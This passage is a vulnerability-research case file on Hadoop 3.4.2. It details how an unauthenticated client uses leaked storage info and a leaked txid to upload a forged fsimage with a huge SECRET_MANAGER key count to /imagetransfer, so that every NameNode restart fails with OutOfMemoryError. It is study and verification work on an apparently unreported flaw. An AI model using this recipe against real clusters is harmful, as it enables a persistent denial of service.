# U34 — `FSImageFormatProtobuf.loadSecretManagerSection` × an fsimage uploaded without credentials: a 96-byte image whose `SECRET_MANAGER` header declares 2³¹ − 1 keys makes every later NameNode start fail with `OutOfMemoryError: Requested array size exceeds VM limit`  <!-- file: hadoop/cases/FSImageFormatProtobuf.loadSecretManagerSection--uploaded-image-declared-count-fails-every-start/FSImageFormatProtobuf.loadSecretManagerSection--uploaded-image-declared-count-fails-every-start.md -->

| Field | Value |
|---|---|
| Case ID | `U34` = `hadoop:U34` (U = unprotected-accumulation case: memory with no applicable control; README "ID prefixes"). Same shape and prefix as U3 (a declared count allocated before the data). Not C: no multiplicity, one allocation per start. Not B: no capacity control on section counts exists to be bypassed; the servlet's requestor and storage-info checks and the recent-image check are access gates, not memory controls (§2.2). Number 34 = next free (1–13 and 30–33 used). |
| From | `hadoop:OC-268` of the phase 1 OOM candidate list (added 2026-12-07 by the phase-2 re-triage under the "reachable interfaces" rule; owner approval 2026-12-07). Not a retry. |
| Phase-1 case file | none. The row comes from the read-only interface analysis [`runs/interfaces-2026-12-07.md`](../../../../capacity-enforcement-exp/hadoop/stage5-oom-clue-find/runs/interfaces-2026-12-07.md) §1 (verdict A2), not from a phase-1 case. No capacity constraint covers the holder. |
| System / pinned source | Hadoop 3.4.2 (`rel/release-3.4.2`), read at `systems/hadoop/source/` of this repository. sha256 of the four files the design rests on is identical to `pc85`'s source tree `/mydata/jingsong-s4/hadoop-base` (checked read-only 2026-12-08): `FSImageFormatProtobuf.java` `c29449f3…`, `ImageServlet.java` `45bd9fd2…`, `FSImage.java` `236e4c8f…`, `FSImageTransactionalStorageInspector.java` `03164334…`. Built distribution `/mydata/jingsong-s4/hadoop-base/hadoop-dist/target/hadoop-3.4.2` on `pc85` (hdfs jar sha256 `87f1a7ae…`, the same as S1/U31); OpenJDK `1.8.0_514`. |
| Stage 1 (design) | Stage-1 OOM-agent session (fresh), working as Jingsong, 2026-12-08. Read-only `ssh pc85` (paths, JDK, default heap); nothing run against any Hadoop daemon. |
| Stage 2 (verify) | Stage-2 OOM-agent session (fresh; did not write the design), working as Jingsong, 2026-12-07 23:17 – 2026-12-08 01:01 MST on `pc85` only (lock held 23:18–01:00); 28 runs, node time 1 h 42 min; amendments A1–A3 in [`amendments.md`](amendments.md) |
| Verdict | **true positive** — `verified-OOM · deployment` (owner rule "every restart fails, 3/3" met: 9/9 starts at 2 GiB and 9/9 at the JVM-default 30.0 GiB) |
| Client type | malicious — anonymous HTTP PUT to /imagetransfer of a crafted 127-byte fsimage declaring numKeys 2^31-1, which fails the next NameNode start; crafted file with a forged count (owner rule 2026-12-08) |

**Domain:** NameNode Java heap (one budget; no direct memory, no container). **Direction:** unprotected accumulation ·
amplification of one declared count (U/K: 2³¹ − 1 declared elements, ≈ 8 GiB requested, from a 96-byte file; no counter).
**Interface:** the NameNode HTTP port 9870, `/imagetransfer` PUT, reachable with no credentials under the default `simple`
auth (README rule "reachable interfaces", 2026-12-07). **Regime:** default (shipped `*-default.xml`, bring-up settings only).
**Owner rule for this case (2026-12-07):** it counts **only with stable reproduction: every restart fails, 3/3** (§2.9).

## Summary

- **Conclusion (stage 2): true positive, `verified-OOM · deployment`.** On pc85 at defaults (`simple` auth) an
  unauthenticated `curl` client read the storage info from one 403 and the checkpoint txid from one 409, then PUT a 127-byte
  image (`SECRET_MANAGER` `numKeys` = 2³¹ − 1) to `/imagetransfer`: 200, installed, nothing purged, NameNode kept serving.
  Every later start failed with `OutOfMemoryError: Requested array size exceeds VM limit` at
  `FSImageFormatProtobuf.java:536` and exit 1: **9/9 starts at 2 GiB and 9/9 at the JVM-default 30.0 GiB** (3 runs × 3
  starts each), never falling back to the older image; deleting the file recovered 13/13. Controls (refused, truthful,
  well-formed uploads) 0/27 OOM. Bounding the pre-allocation (I1) removed the OOM but not the outage (9/9 still exit 1, F1);
  validating counts at upload (I2) removed both (9/9). Details §3, §4.
- **Hypothesis under test (stage 1).** Under `simple` auth, `ImageServlet.doPut` checks the requestor only when security is
  on (`ImageServlet.java:233-235`). Its only other identity gate is the storage-info string, and a wrong guess is answered
  with HTTP 403 whose reason text contains the NameNode's own string (`:246-255`). A txid at least the last checkpoint txid
  + 1,000,000 passes the recent-image check (`:637-654`). The body is then written to disk through a 4 KiB buffer and
  installed as `fsimage_<txid>` with a matching `.md5` (`:666-674`; `FSImage.java:1449-1476`). The running NameNode never
  parses it. At the **next start** the NameNode loads only the image(s) with the highest txid
  (`FSImageTransactionalStorageInspector.java:143-162`), so it loads the planted file first. The protobuf loader then
  allocates `new ArrayList<>(numKeys)` from the `SECRET_MANAGER` section header before reading any key
  (`FSImageFormatProtobuf.java:531-538`). With `numKeys` = 2,147,483,647 this throws `OutOfMemoryError: Requested array
  size exceeds VM limit` at any heap. The error is not caught by the image loop (`FSImage.java:746` catches `Exception`). It
  reaches `NameNode.main`, which logs "Failed to start namenode." and exits with status 1 (`NameNode.java:1975-1977`). The
  file stays, so **every later start fails the same way** until an operator removes `fsimage_<txid>` and its `.md5`.
- **Predicted endpoint:** at the 2 GiB heap and at the JVM-default 30.0 GiB heap, 3 independent runs × 3 starts after
  planting: **9/9 starts per heap** fail with the labelled OOM at `FSImageFormatProtobuf$Loader.loadSecretManagerSection
  (FSImageFormatProtobuf.java:536)` and exit status 1. Before planting, the start succeeds. After the two files are removed,
  the start succeeds and the namespace is intact.
- **Source findings that differ from the report (§2.1 F1–F3):**
  - **(F1)** There is **no fallback to an older image for any failure**, not only for an `Error`. `getLatestImages()`
    returns only the images with the newest txid, one per name directory. The `catch (Exception)` at `FSImage.java:746`
    only moves on to the same txid in another directory. **Any malformed planted image therefore stops every start**,
    with or without an OOM. This affects what the intervention can show (I1 removes the OOM, not the outage; §2.8).
  - **(F2)** The report's "~100-byte image with one `SECRET_MANAGER` section" would **not** reach the allocation.
    `loadInternal` first calls `prog.endStep(…, currentStep)`, and `currentStep` is `null` unless an `INODE` section came
    before. With `null`, `ConcurrentHashMap.containsKey(null)` throws a `NullPointerException`
    (`FSImageFormatProtobuf.java:470`; `StartupProgress.java:126-131`, `:280-285`). The forged image therefore carries an
    empty `INODE` section (96 bytes in all; arm A-NPE checks this).
  - **(F3)** The layout version is checked against the software only during a rolling-upgrade rollback
    (`requireSameLayoutVersion`, `FSImage.java:810`, `FSImageFormatProtobuf.java:364-369`). On a normal start any layout
    version that supports the protobuf format is accepted (`FSImageUtil.java:75-79`).
- **Root cause claimed:** two defects stack. (a) The protobuf image loader sizes lists from section-header counts that
  nothing checks against the section's length. (b) An image upload that, under `simple` auth, accepts any client that
  reads one 403 reply, and installs the bytes without parsing them. Interpretation: a suspected implementation defect
  (count before data), reachable because `simple` auth leaves a checkpoint channel open to everyone (documented insecure
  mode; §1.4).

## 1. Candidate

### 1.1 The candidate row (quoted from `phase1-oom-candidates.md` on 2026-12-08, Status `open`)

> | OC-268 | 2026-12-07 | none | phase-2 (re-triage 2026-12-07) | NameNode fsimage loader at startup, fed by an unauthenticated upload: under `simple` auth the NN's `/imagetransfer` PUT (port 9870) skips its requestor check (`ImageServlet.java:233-235`), and its storage-info gate is leaked in its own 403 text (`:249-251`); a txid ≥ last checkpoint + 10⁶ passes the recent-image check (`:637-654`), and the file is installed as the newest `fsimage_<txid>` with a matching `.md5` (`FSImage.java:1449-1472`). The running NN never parses it, but the next start loads the newest image first (`FSImage.java:682-688`) and the protobuf loader allocates from section-header counts before any data: `SECRET_MANAGER` `newArrayListWithCapacity(numKeys)` (`FSImageFormatProtobuf.java:531-538`), `CACHE_MANAGER` (`:552-559`), `STRING_TABLE` `new HashMap<>(numEntry)` (`:520-528`; `SerialNumberManager.java:131-134`). A ~100-byte file with `numKeys` = 2³¹−1 → `Requested array size exceeds VM limit` at any heap; the OOM is an Error, so no fallback to an older image (`FSImage.java:746`) and the NN fails at every start until the file is removed. Unauthenticated client on 9870. Owner call: an OOM that lands at the next start. Optional arm: a running 2NN loads the same image if the txid aligns with an edit segment (`SecondaryNameNode.java:397-426`). [details](runs/interfaces-2026-12-07.md#14-the-oom-path-the-planted-image-at-the-next-namenode-start-proposed-oc-268) | — | open (counts only with stable reproduction: every restart fails, 3/3; owner answer relayed by session misconfiguration-ab, 2026-12-07) |

### 1.2 Duplicates and what this design covers

- Not U3 (an RPC tokens blob parsed by the ResourceManager), not B32 (DataNode op header), not OC-139…144 (edit logs,
  operator-side). It has U3's shape: a declared count allocated before the data.
- The row names three sites. **`SECRET_MANAGER`** is the test site (the case name). **`CACHE_MANAGER`** (`:552-559`,
  `numPools` at `:557`) is a supporting arm (A-CM). **`STRING_TABLE`** is a note only: `new HashMap<>(numEntry)`
  (`SerialNumberManager.java:131-134`) allocates its table at the first `put`, after one parsed entry. At 2 GiB that
  would be a `Java heap space` OOM for a 2³⁰-slot table; at larger heaps the table is allocated and the next entry
  (`null` at the end of the section) gives a `NullPointerException`. The design does not run it.
- The scope rule keeps fsimage out "unless the interface lets the attacker supply it" (README 2026-12-07). This interface
  does supply it.

### 1.3 Phase-1 case and stage 4

None (§ header). Nothing has been measured on a node for this path before.

### 1.4 JIRA prior art (read only; nothing posted)

Snapshot 2026-12-08 06:03–06:12 UTC, public REST API, scope `project in (HADOOP, HDFS)`, requests ≥ 3 s apart. The raw
JSON is in [`jira/`](jira/): `q1.json` … `q20.json`, the issue files, `queries.tsv` (every JQL with its hit count) and
`snapshot.txt`.

| # | JQL (after the project clause) | Hits | On point |
|---|---|---|---|
| q1 | `text ~ "ImageServlet" AND (text ~ "authentication" OR "unauthenticated" OR "security" OR "authorization")` | 35 | related only: HDFS-1033, HDFS-3405, HDFS-15036, HDFS-14646, HADOOP-20005 (below); the rest are refactors |
| q2 | `text ~ "putimage" OR text ~ "\"PutImage failed\""` | 12 | HDFS-1006 (https when secure), HDFS-3405: related |
| q3 | `text ~ "imagetransfer" AND (text ~ "simple" OR "unauthenticated" OR "malicious" OR "attacker")` | 1 | HDFS-3405 only: none on point |
| q4 | `text ~ "loadSecretManagerSection"` | 0 | — |
| q5 | `text ~ "fsimage" AND (text ~ "\"Requested array size\"" OR "\"array size exceeds\"")` | 1 | HDFS-120 (UTF8 cleanup): none |
| q6 | `text ~ "newArrayListWithCapacity"` | 14 | none (Guava wrappers, xattr and EC code) |
| q7 | `text ~ "isValidRequestor"` | 6 | HDFS-3305, HDFS-5055, HDFS-7359, HDFS-15036, HDFS-17276, HDFS-16356: secure-mode requestor fixes, related |
| q8 | `text ~ "\"This namenode has storage info\""` | 3 | HDFS-7185, HDFS-11209, HDFS-17178: rolling-upgrade mismatches, related |
| q9 | `text ~ "\"Failed to load FSImage file\""` | 5 | HDFS-9648/9652/14396/13596/14771: version/upgrade load failures, related |
| q10 | `text ~ "\"Failed to load image from\"" AND (fallback OR "older image" OR "previous image")` | 1 | HDFS-12918 (Won't Fix; NN fails to start, EC proto): related |
| q11 | `summary ~ "fsimage" AND (summary ~ OOM / OutOfMemory / "out of memory" / heap)` | 0 | — |
| q12 | `text ~ "loadCacheManagerSection" OR text ~ "loadStringTableSection"` | 1 | HDFS-13596: none |
| q13 | `text ~ "\"Rejecting a fsimage due to small time delta\"" OR "\"recent.image.check.enabled\""` | 1 | HDFS-12979 (the recent-image check, fixed 2.10/3.3.0): related |
| q14 | `text ~ "saveDigestAndRenameCheckpointImage" OR (purgeOldStorage AND upload)` | 4 | HDFS-14646, HDFS-16507, HDFS-5889: related |
| q15 | `summary ~ "fsimage" AND (validate OR validation OR verify OR sanity)` | 2 | **HDFS-1481**, **HDFS-15463**: related |
| q16 | `text ~ "ImageServlet" AND ("\"denial of service\"" OR DoS OR CVE)` | 1 | HADOOP-17371 (Jetty bump): none |
| q17 | `text ~ "getLatestImages"` | 4 | HDFS-9569 (log the image name), HDFS-14695, HDFS-1793, HDFS-17104: related |
| q18 | `summary ~ (fsimage OR "image transfer" OR checkpoint) AND summary ~ (authentication OR authorization OR secure OR security OR unauthorized)` | 8 | **HDFS-1033**, HDFS-16794 (Open; a user's Kubernetes bootstrap log, no analysis), Kerberos checkpoint failures: related |
| q19 | `text ~ "fsimage" AND ("\"older image\"" OR "\"previous fsimage\"" OR "\"older fsimage\"")` | 14 | HDFS-13314 (exit after saving a corrupt image), HDFS-15293, HDFS-3716: related |
| q20 | `text ~ "SecretManagerSection"` | 5 | HDFS-6310, HDFS-16437, HDFS-7859: none |

Closest issues, read in full:

| Issue | State | What it says | Match |
|---|---|---|---|
| **HDFS-1033** "In secure clusters, NN and SNN should verify that the remote principal during image and edits transfer" (2010) | Fixed 0.22.0 | "Currently anyone can connect and download image/edits from Namenode." The fix adds the requestor check **for secure clusters only**, which is today's `isValidRequestor` under `isSecurityEnabled()` | related: the open servlet under `simple` is by design; nothing about upload content or loading |
| **HDFS-6368** "TransferFsImage#receiveFile() should perform validation on fsImageName parameter" (2014) | Not A Problem | The reply says `validateRequest` checks that uploads come from an authorized user, and that an attacker needs a compromised NN or superuser. That holds only under Kerberos (`:233`) | related: shows the upload path was judged safe only because of authentication |
| **HDFS-1481** "NameNode should validate fsimage before rolling" (2010) | Fixed 0.23.0 | A truncated 2NN image was installed; the fix is the MD5 of the received bytes (today `Util.receiveFile` + `.md5`). It checks transfer integrity, not content | related |
| **HDFS-15463** "Add a tool to validate FsImage" (2020) | Fixed 3.4.0 | An offline `FsImageValidation` tool (snapshot reference counts); not run on upload | related |
| **HADOOP-20005** "Write a refused fsimage transfer's reason into the response body" (2026-10-05) | Open | `ImageServlet` puts its refusal reason in the HTTP reason phrase (via Jetty's `Response`). This is the channel by which the 403 discloses the storage info; on Jetty 12 the phrase would be lost. 3.4.2 runs Jetty 9.4 | related (concerns the reason channel, not its disclosure) |
| **HDFS-3405** (PUT upload, 2.4.0), **HDFS-12979** (recent-image check), **HDFS-14646** (open; SNN uploads to wrong NN) | Fixed / Fixed / Patch Available | How the PUT path and its txid/time gates came to be | related |
| **HDFS-9569** (log the image being loaded), **HDFS-13314** (exit after saving a corrupt image) | Fixed | Load-failure supportability; HDFS-13314's discussion relies on "`dfs.namenode.num.checkpoints.retained` = 2, so the older image is kept". F1 shows the loader never falls back to it | related |

Git history (`~/jira-s3/hadoop-history.git`, trunk `4593f374` of 2026-12-08): since `rel/release-3.4.2` the four files
changed only in unrelated commits (HDFS-17573, HDFS-17528, HDFS-17380, HDFS-17396, the HADOOP-19670 revert). Trunk still
has `newArrayListWithCapacity(numKeys)` (`:536`), the `endStep(…, currentStep)` (`:470`), the security-only requestor check
(`ImageServlet.java:233`) and `catch (Exception e)` in the image loop (`FSImage.java:747`).

**Prior-art verdict: `new`.** No issue reports allocation from image section counts, an unauthenticated upload under
`simple`, or the missing fallback. Related: the requestor check is secure-mode only by design (HDFS-1033), and the upload
was judged safe because it is authenticated (HDFS-6368). Documented: `simple` auth is documented as unauthenticated
(`SecureMode.md`); nothing documents the image-upload exposure. Stage 3-a re-checks this.

## 2. Design solution (stage 1; frozen)

### 2.1 Mechanism (direction: **unprotected accumulation — amplification of one declared count**; technique notes: U3's single-claim design, [`bypass-playbook.md`](../../../bypass-playbook.md) "accounting mismatch" only for the declared-vs-sent ratio; no multiplicity)

Paths: `NN/` = `hadoop-hdfs-project/hadoop-hdfs/src/main/java/org/apache/hadoop/hdfs/server/namenode/`,
`common/` = `hadoop-common-project/hadoop-common/src/main/java/org/apache/hadoop/` (3.4.2). Every line below was re-read
for this design.

**A. Reachability (upload).**
1. **Registration.** `NameNodeHttpServer.java:247-248`: `addInternalServlet("imagetransfer", "/imagetransfer"
   (ImageServlet.java:79), ImageServlet.class, true)`. `HttpServer2.addInternalServlet` (`common/http/HttpServer2.java:1097-1123`)
   only maps the servlet; `requireAuth` is not used, and internal servlets get no user filters (`:1084-1096`). The global
   filters (`QuotingInputFilter`, `:796`, and others) do not authenticate. Port `dfs.namenode.http-address` =
   `0.0.0.0:9870`, `dfs.http.policy` = `HTTP_ONLY` (`hdfs-default.xml`).
2. **`doPut`** (`ImageServlet.java:537-702`), gates in order:
   - `getAndValidateFSImage` (`:116-127`): only that the NN has finished initialising.
   - `PutImageParams` (`:722-735`): query parameters `txid`, `storageInfo`, `File-Length` (`Util.FILE_LENGTH`,
     `NN/../common/Util.java:68`) and optional `imageFile` (`NameNodeFile` name, default `IMAGE`). `File-Length` ≠ 0,
     `txid` ≠ −1 and a non-empty `storageInfo` are required.
   - `validateRequest` (`:229-256`, called at `:565`). The requestor check runs **only if
     `UserGroupInformation.isSecurityEnabled()`** (`:233-235`). Then, if `storageInfo` ≠ the NN's
     `layoutVersion:namespaceID:cTime:clusterID` (`StorageInfo.toColonSeparatedString`, `StorageInfo.java:131-134`), the
     servlet sends 403 with the text "This namenode has storage info <the NN's string> but the secondary expected <yours>"
     (`:248-251`). `sendError` (`:704-711`) puts that text in the HTTP reason phrase through Jetty's
     `setStatusWithReason` and in `response.sendError`. **One wrong guess discloses the value.**
   - HA state (`:575-586`): the NN must be ACTIVE or OBSERVER. A non-HA NN is always ACTIVE (`NameNode.java:1189-1193`).
   - Concurrency (`:595-611`): 409 if a request with an equal or higher txid is registered. Note: a request refused later
     by the recent-image check returns at `:653` **without removing its entry** (the `remove` is in the `finally` at
     `:686`, which it never enters). That entry then blocks every later upload with an equal or lower txid until the NN
     restarts (stage 2 keeps probe txids below the real one, §2.6).
   - Recent-image check (`:613-654`). An `IMAGE` upload is refused with 409 when **both** `timeDelta` < 0.75 ×
     `dfs.namenode.checkpoint.period` (3600 s → 2700 s) **and** `txid − lastCheckpointTxid` < `dfs.namenode.checkpoint.txns`
     (1,000,000). The 409 text gives both deltas, so it discloses `lastCheckpointTxid`. `lastCheckpointTxid` and
     `lastCheckpointTime` are the loaded image's txid and its file mtime (`FSImage.java:982`). `IMAGE_ROLLBACK` skips the
     check (variant, not run).
   - Existing image (`:657-664`): 409 if `fsimage_<txid>` exists.
3. **Receive** (`:666-672`): `TransferFsImage.handleUploadImageRequest` (`TransferFsImage.java:129-146`) →
   `Util.receiveFile` (`Util.java:199-330`). It writes `fsimage.ckpt_<19-digit txid>` in every image dir through one
   `byte[io.file.buffer.size = 4096]` (`:265`), throttled at `dfs.image.transfer.bandwidthPerSec` = 50 MiB/s, and computes
   the MD5 as it reads. It compares the length with `File-Length` at the end (`:307-314`; on a mismatch the temp file is
   deleted and an `IOException` thrown → 410). The `X-MD5-Digest` header is optional (`:321-327`). No heap grows with the
   upload.
4. **Install** (`:673-674` → `FSImage.saveDigestAndRenameCheckpointImage`, `FSImage.java:1449-1476`): writes
   `fsimage_<txid>.md5` = `"<hex md5> *fsimage_<txid>\n"` (`MD5FileUtils.java:148-158`) from the computed digest, renames
   the temp file to `fsimage_<txid>` (`:1467`), and sets the in-memory `mostRecentCheckpointTxId` to the attacker's txid
   (`:1471-1472`). **The content is never parsed.** HTTP 200, empty body.
5. **Purge** (`:682` → `FSImage.purgeOldStorage`, `:1276-1282` → `NNStorageRetentionManager.purgeOldStorage`,
   `NNStorageRetentionManager.java:113-171`). It keeps the `dfs.namenode.num.checkpoints.retained` = 2 newest images and
   deletes older ones (`:173-205`). It deletes finalized edit segments whose first and last txids are both below
   `purgeLogsFrom` = max(0, second-newest image txid + 1 − `dfs.namenode.num.extra.edits.retained` (1,000,000))
   (`:135-171`; `FileJournalManager.java:199-214`). **Stage-2 rule (§2.6):** with one planted image and one real image
   `fsimage_G` (G < 10⁶), the retained set is {T, G}, `purgeLogsFrom` = 0 and **nothing is deleted**.

**B. Load at the next start.**
6. `NameNode.main` → `createNameNode` → `initialize`. The HTTP server starts first (`NameNode.java:900-904`), then
   `loadNamesystem` (`:817`) → `FSNamesystem.loadFromDisk` → `loadFSImage` (`FSNamesystem.java:1259-1300`,
   `recoverTransitionRead` at `:1275`) → `FSImage.recoverTransitionRead` (`FSImage.java:339`) → `loadFSImage`
   (`:671-775`).
7. **Image selection (F1).** `readAndInspectDirs` for `IMAGE` and `IMAGE_ROLLBACK` (`:684-685`). The inspector lists
   every `fsimage_(\d+)` (`FSImageTransactionalStorageInspector.java:104-121`). **`getLatestImages()` keeps only the
   images with the highest txid** (`:143-162`), so the list holds the planted `fsimage_T`, once per name dir.
   `selectInputStreams(T + 1, seen_txid)` (`FSImage.java:717-719`) finds no segment, and the gap check returns at once
   because T + 1 > `seen_txid` (`FSEditLog.java:1805-1811`). The loop (`FSImage.java:738-751`) loads `imageFiles[i]`.
   `catch (Exception e)` (`:746-750`) logs "Failed to load image from …" and tries the next entry, which is another copy
   of the **same txid**. When all fail: `IOException("Failed to load FSImage file, see error(s) above …")` (`:753-756`).
   An `Error` skips the catch. So an older real image is never tried, whatever the failure.
8. `loadFSImageFile` (`:798-827`) → `loadFSImage(File,…)` (`:943-952`). It requires `fsimage_T.md5`, which exists and
   matches, and compares the digest only **after** the load (`:967-977`). → `FSImageFormat.LoaderDelegator.load`
   (`FSImageFormat.java:216-235`): magic `HDFSIMG1` → protobuf `Loader.load` (`FSImageFormatProtobuf.java:240-259`) →
   `loadInternal` (`:358-490`):
   - `checkFileFormat`: length ≥ 8 and the magic (`FSImageUtil.java:40-51`).
   - `loadSummary` (`:53-81`): the last 4 bytes (big-endian int) = length of the delimited `FileSummary` before them. The
     seek is inside the file, so this allocation is bounded by the file size. Requires `ondiskVersion` = 1 and a layout
     version that supports `PROTOBUF_FORMAT`.
   - The software-version check (`:364-369`) applies only when `requireSameLayoutVersion`, i.e. rolling-upgrade rollback
     (`FSImage.java:808-810`) (F3).
   - The sections are sorted by `SectionName` ordinal (`:380-393`; order `NS_INFO`, `STRING_TABLE`, `EXTENDED_ACL`,
     `ERASURE_CODING`, `INODE`, …, `SECRET_MANAGER`, `CACHE_MANAGER`, `:999-1015`); an unknown name → `IOException`
     (`:418-420`). No sub-sections (parallel load off by default, `DFSConfigKeys.java:1140`). Codec: an absent field
     reads as `""` → no decompression (`FSImageUtil.java:85-86`).
   - `NS_INFO` → `loadNameSystemSection` (`:497-518`): sets generation stamps, block ids and `imgTxId`. Not needed for
     the OOM; included so that the controls load cleanly.
   - `INODE` → `currentStep = new Step(INODES)`; `beginStep`; `loadINodeSection` (`FSImageFormatPBINode.java:364-414`).
     It requires `lastInodeId` ≥ the current 16,384 (`FSDirectory.java:2058-2064`, `SequentialNumber.skipTo`). Then it
     reads inodes until EOF (0 here).
   - **`SECRET_MANAGER`** (`:469-475`): `prog.endStep(LOADING_FSIMAGE, currentStep)` (`:470`). **F2:** with no `INODE`
     section `currentStep` is `null` → `StartupProgress.endStep` → `lazyInitStep` → `ConcurrentHashMap.containsKey(null)`
     → `NullPointerException` (`StartupProgress.java:126-131`, `:280-285`; `PhaseTracking.java:33-34`). That is an
     `Exception` → "Failed to load image from" → exit 1 with no OOM. Then `loadSecretManagerSection(in, prog, step)`
     (`:473`).
9. **The allocation.** `loadSecretManagerSection` (`:531-551`): `SecretManagerSection.parseDelimitedFrom(in)` (a 12-byte
   message); `int numKeys = s.getNumKeys()` (`uint32` field 3, `fsimage.proto:337`); **`Lists.newArrayListWithCapacity
   (numKeys)` (`:535-536`)** → `org.apache.hadoop.util.Lists.newArrayListWithCapacity` (`common/util/Lists.java:128-132`;
   it only rejects negatives) → `new ArrayList<>(2147483647)` → `new Object[2147483647]`. HotSpot (JDK 8, 64-bit) refuses
   arrays longer than 2,147,483,645 elements → **`java.lang.OutOfMemoryError: Requested array size exceeds VM limit`**,
   whatever the heap. Checked on JDK `1.8.0_514` in a plain test JVM on 2026-12-08, not Hadoop:
   `new ArrayList<>(2147483647)` gives this message at `-Xmx2g`; `1,073,741,823` and `2,147,483,645` give
   `Java heap space` at `-Xmx2g`.
   - `numTokens` (`:537-538`) and `CACHE_MANAGER` `numPools`/`numDirectives` (`:555-559`) are the same pattern.
   - An `Object[1,073,741,823]` (4 GiB with compressed oops) gives `Java heap space` wherever the old generation cannot
     hold 4 GiB (2 GiB heap). Where it fits, the loop adds `null` 2³⁰ times (`parseDelimitedFrom` returns `null` at EOF),
     then `DelegationTokenSecretManager.loadSecretManagerState` dereferences the first `null` → `NullPointerException`
     (`DelegationTokenSecretManager.java:201-203`) → the `Exception` path of step 7.
10. **Exit.** The `OutOfMemoryError` propagates through `FSNamesystem.loadFSImage`, which closes the image in its
    `finally` (`FSNamesystem.java:1298-1302`), and through the `NameNode` constructor, which catches only `IOException` /
    `HadoopIllegalArgumentException`. It reaches `NameNode.main`: `LOG.error("Failed to start namenode.", e);
    terminate(1, e)` (`NameNode.java:1975-1977`) → `ExitUtil` logs "Exiting with status 1: java.lang.OutOfMemoryError:
    Requested array size exceeds VM limit" (`ExitUtil.java:241`) → `System.exit(1)`. The shutdown hook prints
    `SHUTDOWN_MSG`.
11. **Persistence.** A failed start writes nothing to the name dir. `seen_txid` is written only by segment start, format
    and save. `initEditLog` → `recoverUnclosedStreams` may finalize an in-progress segment left by an earlier stop. The
    planted file stays, so the next start repeats steps 7–10. **Recovery:** remove `fsimage_T` and `fsimage_T.md5`. The
    newest image is again `fsimage_G`, its edits up to `seen_txid` are intact, and the start succeeds.

**Direction.** No control's contract covers the allocation. `ipc.maximum.data.length` covers RPC frames, not HTTP. The
protobuf message size limit covers a message's bytes, not a count field's value. The MD5 checks transfer integrity. The
storage-info and recent-image checks are access gates, and both disclose their secret. By the protocol this is
**unprotected accumulation** of the amplification kind. The isolated variable is the **declared count** in the planted
image at a fixed image shape. The endpoint is reached at each start, not by accumulation over time.

### 2.2 Protection map

| Domain | Allocation and owner; release | Local contract | Scope and multiplicity | Aggregate coverage | Lifetime | Budget |
|---|---|---|---|---|---|---|
| **D1 declared-count lists** (`SECRET_MANAGER` keys/tokens; `CACHE_MANAGER` pools/directives) | `new Object[n]` in `ArrayList(int)` from `FSImageFormatProtobuf.java:536`, `:538`, `:557`, `:559`; owner: the loader's local variables on thread `main`; released when the method returns or throws | **none**: `n` comes from the section header and is checked only for `< 0` (`Lists.java:130`); implicit bound: `uint32` → `int` ≤ 2³¹ − 1 and the JVM array limit 2,147,483,645 | one list per section per start; one start at a time | none | transient (the start) | NN Java heap |
| **D2 upload body** | `Util.receiveFile` 4 KiB buffer → disk (`Util.java:265`) | `File-Length` must equal the bytes received; no maximum; 50 MiB/s throttle | per request; concurrent uploads refused (`:595-611`) | — | per request | disk, not heap |
| **D3 access gates** | `isValidRequestor` (secure mode only, `:233`); storage info (`:246-255`, disclosed in the 403); HA state (`:575-586`); recent-image (`:637-654`, passed by txid ≥ last + 10⁶, last disclosed in the 409); existing file (`:657-664`) | not memory controls | per request | — | — | — |
| **D4 image selection and fallback** | `getLatestImages` (newest txid only, `FSImageTransactionalStorageInspector.java:143-162`); `catch (Exception)` (`FSImage.java:746`) | turns one bad newest image into a start failure (F1) | per start | — | until the file is removed | — |
| **D5 MD5** | `.md5` written from the received bytes (`FSImage.java:1458-1460`), compared after load (`:967-977`) | integrity of transfer only | — | — | — | — |
| **D6 `STRING_TABLE`** (note) | `new HashMap<>(numEntry)` (`SerialNumberManager.java:131-134`); the table is allocated at the first `put` | none | — | — | — | not run (§1.2) |

### 2.3 Configuration and budget audit

- **Node:** `pc85` only (`pc85.cloudlab.umass.edu`). Read-only check 2026-12-08 01:00 EST: 32 cores, 125 GiB RAM, an 8 GiB
  swap partition `/dev/sda99` (unused), `/mydata` 707 GB free, no Java process, `/mydata/s4/` without `NODE-LOCK`,
  `/mydata/jingsong-oom/` holds `S1`, `S1-holder`, `U31` (leave them alone). Python 3.10.12. The JDK 8 default for a JVM
  without `-Xmx` is **`MaxHeapSize` = 32,210,157,568 B = 30.0 GiB**, with `UseCompressedOops` true and `UseParallelGC`
  true. The kernel (`5.15.0-203-generic`, cgroup v2) is as recorded by U31.
- **Build:** `cp -a` of the distribution `/mydata/jingsong-s4/hadoop-base/hadoop-dist/target/hadoop-3.4.2` to
  `/mydata/jingsong-oom/U34/dist-base` (the source is never modified). Diagnostic copies `dist-i1` and `dist-i2` are
  described in §2.8. The base hdfs jar must have sha256 `87f1a7ae…`.
- **JDK/GC:** every daemon runs with `JAVA_HOME=/usr/lib/jvm/java-8-openjdk-amd64` (`1.8.0_514`); PATH `java` is JDK 11.
  The shipped `hadoop-env.sh` sets no GC or OOM flag, so Parallel GC is used.
- **Settings on the path (all shipped defaults; V6), recorded per run with `hdfs getconf -confKey`:**
  `hadoop.security.authentication` simple; `dfs.http.policy` HTTP_ONLY; `dfs.namenode.http-address` 0.0.0.0:9870;
  `dfs.namenode.checkpoint.period` 3600; `dfs.namenode.checkpoint.txns` 1000000; `dfs.namenode.num.checkpoints.retained` 2;
  `dfs.namenode.num.extra.edits.retained` 1000000; `dfs.namenode.max.extra.edits.segments.retained` 10000;
  `dfs.image.transfer.bandwidthPerSec` 52428800; `io.file.buffer.size` 4096; `dfs.image.compress` false;
  `dfs.image.parallel.load` false; `dfs.ha.namenodes.*` unset (non-HA); no SecondaryNameNode (node-requirements layout).
  No capacity constraint applies to D1.
- **Bring-up (environment):** U31's `mkconf.sh` unchanged: `fs.defaultFS=hdfs://pc85.cloudlab.umass.edu:8020`,
  `hadoop.tmp.dir`, name and data dirs under the run folder, `dfs.replication=1`. One name dir (the default layout).
  Full `*-site.xml` kept per run.
- **Daemon start (every NameNode start, the same command):** foreground under a transient scope so that the exit status
  is recorded first-hand. As U3's RM, the JVM command line equals `hdfs --daemon start namenode`'s; only the log target
  is the console, which is written to the start's `nn.out`:
  ```
  SCOPE="sudo -n systemd-run --scope -q -p MemorySwapMax=0 --uid=$(id -u) --gid=$(id -g) -- /usr/bin/env JAVA_HOME=$J8 \
         HADOOP_CONF_DIR=$R/conf HADOOP_LOG_DIR=$S HADOOP_PID_DIR=$R/pids PATH=$PATH USER=$(id -un) HOME=$HOME $HEAPENV"
